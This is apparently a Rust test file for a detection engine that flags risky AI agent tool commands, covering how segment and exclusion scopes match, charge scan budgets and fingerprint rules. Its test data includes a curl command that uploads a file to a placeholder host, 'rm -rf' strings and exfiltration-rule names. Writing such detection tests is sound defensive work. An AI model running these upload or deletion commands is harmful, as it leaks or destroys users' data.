//! Tests pinning the scope modifiers (`|segment`, `|exclusion_segment`,
//! `|recorded_exclusion`): loading, matching, budget, spans and fingerprints.

use super::super::test_rules::uuid;
use super::super::{
    MatchScope, SEGMENT_SCOPE_TARGETS, load_rule_set_from_documents,
    provenance::rule_v1_fingerprint,
};

const ISSUE_EXAMPLE: &str =
    "curl --data @f https://example.invalid/upload; curl https://example.invalid/file";

/// A one-rule document: a command selection and its filter, then a tool
/// result selection. `scope` is a `      scope: <name>\n` line naming the scope
/// modifier of every key, or empty for none.
fn document(scope: &str, selection: &str, exclusion: &str) -> String {
    let scope = match scope.trim().strip_prefix("scope: ") {
        Some(name) => format!("|{name}"),
        None => String::new(),
    };
    format!(
        "title: Synthetic scope rule\nid: {}\nname: rule.synthetic\ntaxonomy: telltale\n\
         logsource:\n    product: ai_agent\n    category: tool_activity\n\
         detection:\n    selection_command:\n        tool.command|re{scope}: '{selection}'\n\
         \x20   filter_command:\n        tool.command|re{scope}: '{exclusion}'\n\
         \x20   selection_tool_result:\n        tool.result|re{scope}: synthetic\n\
         \x20   condition: (selection_command and not filter_command) or selection_tool_result\n\
         level: high\ntelltale:\n    category: execution\n    score: 60\n\
         \x20   explanation: Synthetic explanation\n    tags: [a]\n",
        uuid("rule.synthetic")
    )
}

fn command_rule(scope: &str, selection: &str, exclusion: &str) -> String {
    let document = document(scope, selection, exclusion);
    let start = document.find("    selection_tool_result:").unwrap();
    let end = document.find("    condition:").unwrap();
    format!("{}{}", &document[..start], &document[end..])
        .replace(" or selection_tool_result\n", "\n")
}

fn arguments_rule(scope: &str, selection: &str, exclusion: &str) -> String {
    command_rule(scope, selection, exclusion)
        .replace("tool.command|", "tool.arguments|")
        .replace("_command", "_arguments")
}

fn fingerprint(document: &str) -> String {
    rule_v1_fingerprint(
        &load_rule_set_from_documents(&[document], None)
            .expect("rules")
            .compatibility_export(),
    )
}

fn error(document: &str) -> String {
    load_rule_set_from_documents(&[document], None)
        .expect_err("rejected")
        .to_string()
}

fn content(document: &str) -> super::super::RuleV1ContentMatcher {
    load_rule_set_from_documents(&[document], None)
        .expect("rules")
        .compatibility_export()
        .rules()[0]
        .compile_content_matcher(&mut Default::default())
        .expect("content matcher")
}

#[test]
fn field_scope_is_the_default_and_keeps_its_fingerprint() {
    // Captured from the base binary before `scope` existed, for this exact
    // document without a scope line.
    const BEFORE_SCOPE: &str =
        "sha256:9399d3fa8892002e81886efffab30e626cf62fb7bad28a4c7a916ef7cb429b0d";
    let omitted = document("", "synthetic", "benign");
    assert_eq!(fingerprint(&omitted), BEFORE_SCOPE);
    let export = load_rule_set_from_documents(&[&omitted], None)
        .unwrap()
        .compatibility_export();
    assert!(
        export.rules()[0]
            .matchers
            .iter()
            .all(|matcher| matcher.scope == MatchScope::Field)
    );
}

#[test]
fn segment_scope_changes_the_fingerprint() {
    let field = command_rule("", "synthetic", "benign");
    let segment = command_rule("      scope: segment\n", "synthetic", "benign");
    assert_ne!(fingerprint(&field), fingerprint(&segment));
    assert_eq!(
        fingerprint(&segment),
        fingerprint(&segment.replace('\n', "\r\n"))
    );
}

#[test]
fn a_field_and_a_segment_matcher_with_the_same_pattern_both_stay_identified() {
    let base = command_rule("", "synthetic", "x").replace(
        "    selection_command:\n        tool.command|re: 'synthetic'\n    filter_command:\n        tool.command|re: 'x'\n    condition: selection_command and not filter_command\n",
        "    selection:\n        - tool.command|re: synthetic\n    condition: selection\n",
    );
    // Rule v2 compiles a field once, so the second matcher is added to the
    // compiled form directly.
    let field = load_rule_set_from_documents(&[&base], None)
        .unwrap()
        .compatibility_export()
        .rules()[0]
        .clone();
    let mut both = field.clone();
    let mut segment = both.matchers[0].clone();
    segment.scope = MatchScope::Segment;
    both.matchers.push(segment);
    assert_eq!(
        both.canonical_matchers()
            .iter()
            .map(|matcher| matcher.scope)
            .collect::<Vec<_>>(),
        [MatchScope::Field, MatchScope::Segment]
    );
    assert_ne!(
        super::super::provenance::rule_v1_rule_fingerprint(&field),
        super::super::provenance::rule_v1_rule_fingerprint(&both)
    );
}

#[test]
fn invalid_scopes_fail_at_load_with_a_clear_error() {
    let unknown = error(&command_rule("      scope: line\n", "x", "y"));
    assert!(unknown.contains("`line`"), "{unknown}");
    let prose = error(&document("      scope: segment\n", "x", "y"));
    assert!(
        prose.contains("tool.result") && prose.contains("segment"),
        "{prose}"
    );
    for (field, target) in super::super::rule_v2::FIELD_TARGETS {
        let rule = command_rule("      scope: segment\n", "x", "y")
            .replace("tool.command|", &format!("{field}|"))
            .replace("category: tool_activity", "category: agent_activity");
        let category = if field.starts_with("message.") {
            "message"
        } else {
            "tool_activity"
        };
        let rule = rule.replace("category: agent_activity", &format!("category: {category}"));
        assert_eq!(
            load_rule_set_from_documents(&[&rule], None).is_ok(),
            SEGMENT_SCOPE_TARGETS.contains(target),
            "{field}"
        );
    }
    // The scope modifiers name exactly the non-default scopes.
    assert_eq!(MatchScope::default(), MatchScope::Field);
    for (value, scope) in super::super::rule_v2::SCOPE_MODIFIERS.iter().zip([
        MatchScope::Segment,
        MatchScope::ExclusionSegment,
        MatchScope::RecordedExclusion,
    ]) {
        assert_eq!(scope.as_str(), *value);
        let export = load_rule_set_from_documents(
            &[&command_rule(&format!("      scope: {value}\n"), "x", "y")],
            None,
        )
        .unwrap()
        .compatibility_export();
        assert_eq!(export.rules()[0].matchers[0].scope, scope);
    }
}

#[test]
fn segment_scope_applies_selection_and_exclusion_to_the_same_segment() {
    // The exclusion is not quote-aware itself, so only the segmenter keeps a
    // quoted or escaped separator from hiding it.
    let upload = "--data";
    let field = content(&command_rule("", r"curl\b[^;|]*https://", upload));
    let segment = content(&command_rule(
        "      scope: segment\n",
        r"curl\b[^;|]*https://",
        upload,
    ));
    let cases = [
        (ISSUE_EXAMPLE, false, true),
        (
            "curl --data @f https://example.invalid/upload https://example.invalid/file",
            false,
            false,
        ),
        // Quoted separators do not split a segment.
        (
            "curl https://example.invalid/upload -H 'X: a;b' --data @f",
            false,
            false,
        ),
        (
            "curl https://example.invalid/upload -H \"X: a|b\" --data @f",
            false,
            false,
        ),
        // An escaped separator does not split either.
        (
            "curl https://example.invalid/upload -H X:a\\;b --data @f",
            false,
            false,
        ),
        (
            "curl https://example.invalid/upload && echo --data",
            false,
            true,
        ),
        ("echo none", false, false),
    ];
    for (command, field_match, segment_match) in cases {
        let fields = [("command", command)];
        assert_eq!(
            !field.matching_fields(&fields).is_empty(),
            field_match,
            "field: {command}"
        );
        assert_eq!(
            !segment.matching_fields(&fields).is_empty(),
            segment_match,
            "segment: {command}"
        );
    }
}

#[test]
fn compiled_rule_sets_evaluate_segment_scope_like_the_content_matcher() {
    let rules = load_rule_set_from_documents(
        &[&command_rule(
            "      scope: segment\n",
            r"curl\b[^;|]*https://",
            r"curl\b[^;|]*--data",
        )],
        None,
    )
    .unwrap();
    let matched = rules
        .evaluate(&[("command", ISSUE_EXAMPLE)])
        .unwrap()
        .expect("match");
    assert_eq!(matched.rule_ids, ["rule.synthetic"]);
    // Evidence is the whole field, not the segment.
    assert_eq!(matched.evidence[0].field, "command");
    assert_eq!(matched.evidence[0].redacted_value, ISSUE_EXAMPLE);
    assert!(
        rules
            .evaluate(&[("command", "curl --data @f https://example.invalid/x")])
            .unwrap()
            .is_none()
    );
}

#[test]
fn anchors_apply_per_segment_and_spans_stay_field_relative() {
    let anchored = content(&command_rule("      scope: segment\n", "^rm -rf$", "^$"));
    let text = "cd /tmp &&   rm -rf  ;  ls";
    let fields = [("command", text)];
    let spans = anchored
        .try_matching_spans(&fields, &mut |_| Ok::<_, std::convert::Infallible>(()))
        .unwrap();
    assert_eq!(spans.len(), 1);
    let (_, value, range) = &spans[0];
    assert_eq!(&value[range.clone()], "rm -rf");
    assert_eq!(range.start, text.find("rm").unwrap());
    let unanchored = content(&command_rule("", "^rm -rf$", "^$"));
    assert!(unanchored.matching_fields(&[("command", text)]).is_empty());
    // A pattern cannot span segments.
    let spanning = content(&command_rule("      scope: segment\n", "a.*b", "^$"));
    assert!(spanning.matching_fields(&[("command", "a; b")]).is_empty());
    assert!(!spanning.matching_fields(&[("command", "a b")]).is_empty());
}

const EXCLUSION_SCOPE: &str = "      scope: exclusion_segment\n";

#[test]
fn exclusion_segment_drops_only_matches_inside_an_excluded_segment() {
    let rule = content(&command_rule(EXCLUSION_SCOPE, "curl", "secret"));
    let matched = |value: &str| !rule.matching_fields(&[("command", value)]).is_empty();
    assert!(!matched("curl secret"));
    assert!(!matched("curl secret; echo ok"));
    assert!(!matched("none"));
    assert!(matched("curl secret; curl ok"));
    assert!(matched("curl ok; curl secret"));
    assert!(matched("echo secret; curl ok"));

    // The selection reads the field: `^` anchors to it, and a match that crosses
    // segments counts even though a segment holds the exclusion.
    let anchored = content(&command_rule(EXCLUSION_SCOPE, "^curl", "secret"));
    assert!(
        anchored
            .matching_fields(&[("command", "echo; curl ok")])
            .is_empty()
    );
    let crossing = content(&command_rule(EXCLUSION_SCOPE, "a; b", "a"));
    assert!(!crossing.matching_fields(&[("command", "a; b")]).is_empty());

    // A continuation before a separator is not part of the excluded statement,
    // but one that continues the command keeps its text in the segment.
    let exact = content(&command_rule(EXCLUSION_SCOPE, "curl", "^curl x$"));
    let exact_match = |value: &str| !exact.matching_fields(&[("command", value)]).is_empty();
    assert!(!exact_match("curl x \\\n&& echo ok"));
    assert!(exact_match("curl x \\\n  -d y"));
    assert!(exact_match("curl x \\\\"));
}

#[test]
fn exclusion_segment_reads_one_exact_json_shape_and_only_to_drop_a_match() {
    let exclusion = "^curl secret$";
    let rule = content(&arguments_rule(EXCLUSION_SCOPE, "curl", exclusion));
    let matched = |value: &str| !rule.matching_fields(&[("arguments", value)]).is_empty();

    // Every selection match in the command is excluded: the match is dropped.
    assert!(!matched(r#"{"cmd":"curl secret"}"#));
    assert!(!matched(r#"{"cmd":"curl secret; echo ok","workdir":"/w"}"#));
    assert!(!matched(r#"{"command":["bash","-lc","curl secret"]}"#));
    // The raw text decides everything else.
    assert!(matched(r#"{"cmd":"curl secret; curl ok"}"#));
    assert!(matched(r#"{"cmd":"curl secret","description":"curl ok"}"#));
    assert!(matched(r#"{"cmd":"curl secret","args":"x"}"#));
    assert!(matched(r#"{"note":"curl secret"}"#));
    assert!(matched(r#"{"cmd":"curl secret""#));
    // A command without a selection match leaves the raw text to decide.
    let raw_only = content(&arguments_rule(EXCLUSION_SCOPE, "curl.,.x", exclusion));
    assert!(
        !raw_only
            .matching_fields(&[("arguments", r#"{"cmd":"curl","x":1}"#)])
            .is_empty()
    );

    // The rest of the command is read as one line, as raw JSON lets a selection
    // cross its escaped line breaks. The excluded segment is not part of it.
    let crossing = content(&arguments_rule(
        EXCLUSION_SCOPE,
        "curl(?:.*ok| secret)",
        exclusion,
    ));
    let crosses = |value: &str| !crossing.matching_fields(&[("arguments", value)]).is_empty();
    assert!(crosses(r#"{"cmd":"curl secret; curl \nok"}"#));
    assert!(!crosses(r#"{"cmd":"curl secret; echo \nok"}"#));

    // The reader only drops: text the raw field does not match stays unmatched.
    let escaped = format!("{{\"cmd\":\"{}u0063url ok\"}}", char::from(92));
    assert!(!matched(&escaped));

    // Outside the excluded segments the raw spelling still decides, however
    // JSON escapes it.
    let quoted = content(&arguments_rule(
        EXCLUSION_SCOPE,
        "curl [^\"]*ok",
        "^curl ok$",
    ));
    let quotes = |value: &str| !quoted.matching_fields(&[("arguments", value)]).is_empty();
    assert!(!quotes(r#"{"cmd":"curl ok; curl \"ok"}"#));
    let hidden = format!("{{\"cmd\":\"curl ok; curl {}u0022ok\"}}", char::from(92));
    assert!(quotes(&hidden));

    // Other targets and scopes never read it.
    let shaped = r#"{"cmd":"curl secret"}"#;
    let command = content(&command_rule(EXCLUSION_SCOPE, "curl", exclusion));
    assert!(!command.matching_fields(&[("command", shaped)]).is_empty());
    let segment = content(&arguments_rule("      scope: segment\n", "curl", exclusion));
    assert!(!segment.matching_fields(&[("arguments", shaped)]).is_empty());
    let field = content(&arguments_rule("", "curl", exclusion));
    assert!(!field.matching_fields(&[("arguments", shaped)]).is_empty());
}

#[test]
fn json_spelling_blanks_each_range_in_every_literal_that_decodes_to_the_text() {
    use crate::segment::blank_json_spelling;
    let slash = char::from(92);
    // A decoded e-acute and a surrogate pair, each spelled as escapes.
    let (acute, pair) = (format!("{slash}u00e9"), format!("{slash}ud83d{slash}ude00"));
    let raw = format!(
        "{{\"cmd\":\"a{slash}\"b {acute}{pair}; c\",\"note\":\"a{slash}\"b {acute}{pair}; c\",\"x\":\"a\"}}"
    );
    let text = "a\"b \u{e9}\u{1f600}; c";
    // The first range covers the escaped quote, the second both escaped characters.
    let blanked = blank_json_spelling(&raw, text, &[0..3, 4..10]).expect("decoded");
    let literal = format!("{}; c", " ".repeat(5 + acute.len() + pair.len()));
    assert_eq!(
        blanked,
        format!("{{\"cmd\":\"{literal}\",\"note\":\"{literal}\",\"x\":\"a\"}}")
    );
    // A line break reads as a space, as in the one-line remainder.
    let lines = format!("{{\"cmd\":\"a{slash}nb\",\"x\":\"a\"}}");
    assert_eq!(
        blank_json_spelling(&lines, "a\nb", &[]).as_deref(),
        Some("{\"cmd\":\"a  b\",\"x\":\"a\"}")
    );
    // Nothing decodes to the text, or a literal does not decode: no result.
    assert_eq!(blank_json_spelling(&raw, "other", &[]), None);
    let lone = format!("{{\"cmd\":\"{slash}ud83d\"}}");
    assert_eq!(blank_json_spelling(&lone, "x", &[]), None);
}

#[test]
fn exclusion_segment_charges_each_scan_before_it_runs() {
    let visits = |matcher: &super::super::RuleV1ContentMatcher, name: &str, value: &str| {
        let mut visits = Vec::new();
        matcher
            .try_matching_fields(&[(name, value)], &mut |bytes| {
                visits.push(bytes);
                Ok::<_, ()>(())
            })
            .unwrap();
        visits
    };
    // Name, the selection scan, the segmentation pass, then one byte over each
    // holding segment that an exclusion scan reads.
    let command = content(&command_rule(EXCLUSION_SCOPE, "curl", "secret"));
    assert_eq!(
        visits(&command, "command", "curl secret; curl ok"),
        [7, 20, 20, 12, 8]
    );

    let arguments = content(&arguments_rule(EXCLUSION_SCOPE, "curl", "secret"));
    // The parse, the command's scans and exclusion, the remainder's pass, exclusion
    // and scan, each other string, then the raw text's blanking pass and scan.
    let (dropped, text) = (r#"{"cmd":"curl secret","workdir":"/w"}"#, "plain");
    assert_eq!(
        visits(&arguments, "arguments", dropped),
        [9, 36, 11, 11, 12, 11, 12, 0, 2, 36, 36]
    );
    // No parse is charged for text that cannot be JSON.
    assert_eq!(visits(&arguments, "arguments", text), [9, 5, 5]);
    assert_eq!(
        arguments.try_matching_fields(&[("arguments", dropped)], &mut |_| Err("exhausted")),
        Err("exhausted")
    );
}

/// Whether a segment is excluded is asked once, however many matches it holds, so
/// that a text costs no more than in proportion to its length.
#[test]
fn an_exclusion_is_decided_once_for_a_segment() {
    let rules = super::super::load_default_rule_set().unwrap();
    let mut cache = Default::default();
    for (rule, first, piece) in [
        ("exfil.azcopy_upload", "echo ", "azcopy c "),
        ("exfil.outbound_upload", "", "aws s3 cp s3://a "),
    ] {
        let export = rules.compatibility_export();
        let rule = export.rules().iter().find(|one| one.id == rule).unwrap();
        let matcher = rule.compile_content_matcher(&mut cache).unwrap();
        for bytes in [1_000, 5_000, 60_000] {
            let text = first.to_owned() + &piece.repeat(bytes / piece.len());
            let json = serde_json::json!({ "cmd": &text }).to_string();
            for (name, value) in [("command", &text), ("arguments", &json)] {
                let mut visits = 0;
                let charge = &mut |bytes| {
                    visits += bytes;
                    Ok::<_, ()>(())
                };
                let fields = [(name, value.as_str())];
                let found = matcher.try_matching_fields(&fields, charge);
                assert_eq!(found, Ok(Vec::new()), "{name} {bytes}");
                assert!(visits <= 12 * value.len(), "{name} {bytes}: {visits}");
            }
        }
    }
}

/// The exclusion of a match is that of the segment that holds it, as when it was
/// asked again for each match.
#[test]
fn a_match_is_excluded_as_its_segment_is() {
    let pieces = [
        "need", "le", "needle", " ", ";", "\n", "quoted", "\"", "'", "\\", "&", "|", "x",
    ];
    let [selection, exclusion] = ["need[ ;]*le", "quoted"];
    let matcher = content(&command_rule(EXCLUSION_SCOPE, selection, exclusion));
    let selection = regex::Regex::new(selection).unwrap();
    let mut seed = 7_u64;
    let (mut excluded, mut counted) = (0, 0);
    for _ in 0..20_000 {
        let mut text = String::new();
        for _ in 0..12 {
            seed = seed.wrapping_mul(6_364_136_223_846_793_005).wrapping_add(1);
            text += pieces[(seed >> 33) as usize % pieces.len()];
        }
        let segments = super::super::segment::segments(&text).collect::<Vec<_>>();
        let expected = selection.find_iter(&text).find(|found| {
            let holds =
                |s: &&std::ops::Range<usize>| s.start <= found.start() && found.end() <= s.end;
            let holding = segments.iter().find(holds);
            !holding.is_some_and(|segment| text[segment.clone()].contains(exclusion))
        });
        let fields = [("command", text.as_str())];
        let spans = matcher.try_matching_spans(&fields, &mut |_| Ok::<_, ()>(()));
        let span = spans.unwrap().first().map(|(_, _, span)| span.clone());
        assert_eq!(span, expected.map(|found| found.range()), "{text:?}");
        excluded += usize::from(expected.is_none() && selection.is_match(&text));
        counted += usize::from(expected.is_some());
    }
    assert!(excluded > 500 && counted > 500, "{excluded} {counted}");
}

#[test]
fn segment_scope_charges_each_scan_before_it_runs() {
    let matcher = content(&command_rule("      scope: segment\n", "needle", "quoted"));
    let mut visits = Vec::new();
    let fields = [
        ("command", "x; needle quoted ; needle"),
        ("command", "none"),
    ];
    let matched = matcher
        .try_matching_fields(&fields, &mut |bytes| {
            visits.push(bytes);
            Ok::<_, ()>(())
        })
        .unwrap();
    assert_eq!(matched, [("command", "x; needle quoted ; needle")]);
    // Name, the segmentation pass, then each segment plus one byte: `x` misses,
    // `needle quoted` matches and is excluded, `needle` counts. The second
    // field is segmented and its only segment misses.
    assert_eq!(visits, [7, 25, 2, 14, 14, 7, 7, 7, 4, 5]);
    assert_eq!(
        matcher.try_matching_fields(&fields, &mut |_| Err("exhausted")),
        Err("exhausted")
    );
    // The segmentation pass is charged before any segment is scanned.
    let mut budget: usize = 31;
    assert_eq!(
        matcher.try_matching_fields(&fields, &mut |bytes| {
            budget = budget.checked_sub(bytes).ok_or("exhausted")?;
            Ok(())
        }),
        Err("exhausted")
    );
}

#[test]
fn case_insensitive_defaults_apply_to_segment_scope() {
    let rule = command_rule("      scope: segment\n", "needle", "quoted").replace("|re|", "|re|i|");
    let matcher = content(&rule);
    assert!(
        matcher
            .matching_fields(&[("command", "NEEDLE QUOTED")])
            .is_empty()
    );
    assert!(
        !matcher
            .matching_fields(&[("command", "NEEDLE QUOTED; NEEDLE")])
            .is_empty()
    );
}

#[test]
fn documented_segment_scope_example_behaves_as_described() {
    // The `detection` block from docs/detection-model.md, verbatim. The root
    // catalog tests check doc consistency outside the crate package boundary.
    let rule = "title: Synthetic segment rule\nid: 3f2504e0-4f89-41d3-9a0c-0305e82c3301\nname: rule.synthetic\ntaxonomy: telltale\nlogsource:\n    product: ai_agent\n    category: tool_activity\ndetection:\n    selection:\n        tool.command|re|segment: '\\bcurl\\b[^;|\\n]*https?://'\n    filter:\n        tool.command|re|segment: '\\bcurl\\b[^;|\\n]*--data'\n    condition: selection and not filter\nlevel: low\ntelltale:\n    category: download\n    score: 20\n    explanation: Synthetic explanation\n";
    let matcher = content(rule);
    assert!(
        !matcher
            .matching_fields(&[("command", ISSUE_EXAMPLE)])
            .is_empty()
    );
    assert!(
        matcher
            .matching_fields(&[("command", "curl --data @f https://example.invalid/upload")])
            .is_empty()
    );
}

/// A reading's match counts unless the recorded text matches the exclusion, and
/// is placed where its bytes sit in the recorded text.
#[test]
fn recorded_exclusion_judges_a_reading_by_the_recorded_text() {
    use super::super::QuoteReading;
    let rules = load_rule_set_from_documents(
        &[&command_rule(
            "      scope: recorded_exclusion\n",
            "rm secret",
            "^note ",
        )],
        None,
    )
    .expect("rules");
    let matcher = rules.compatibility_export().rules()[0]
        .compile_content_matcher(&mut Default::default())
        .expect("matcher");
    assert!(matcher.reads_quote_free_text());
    let find = |raw: &str| {
        let (text, origin) = super::super::unquoted_with_origin(raw);
        let readings = [QuoteReading {
            raw,
            text: &text,
            origin: &origin,
        }];
        let fields = [("command", raw)];
        matcher
            .try_matching_spans_reading(&fields, &readings, &mut |_| {
                Ok::<_, std::convert::Infallible>(())
            })
            .unwrap()
            .into_iter()
            .map(|(_, _, span)| span)
            .collect::<Vec<_>>()
    };
    // Only the reading selects; the recorded text is no excluded command.
    assert_eq!(find("echo; \"r\"m secret"), vec![(7..17)]);
    // The recorded text is excluded, so its reading is too.
    assert!(find("note \"r\"m secret").is_empty());
    assert!(find("note rm secret").is_empty());
    // Nothing selects.
    assert!(find("echo \"hello\"").is_empty());
    // Without readings the matcher reads the recorded text alone.
    let fields = [("command", "echo; \"r\"m secret")];
    let none = matcher
        .try_matching_spans(&fields, &mut |_| Ok::<_, std::convert::Infallible>(()))
        .unwrap();
    assert!(none.is_empty());
}
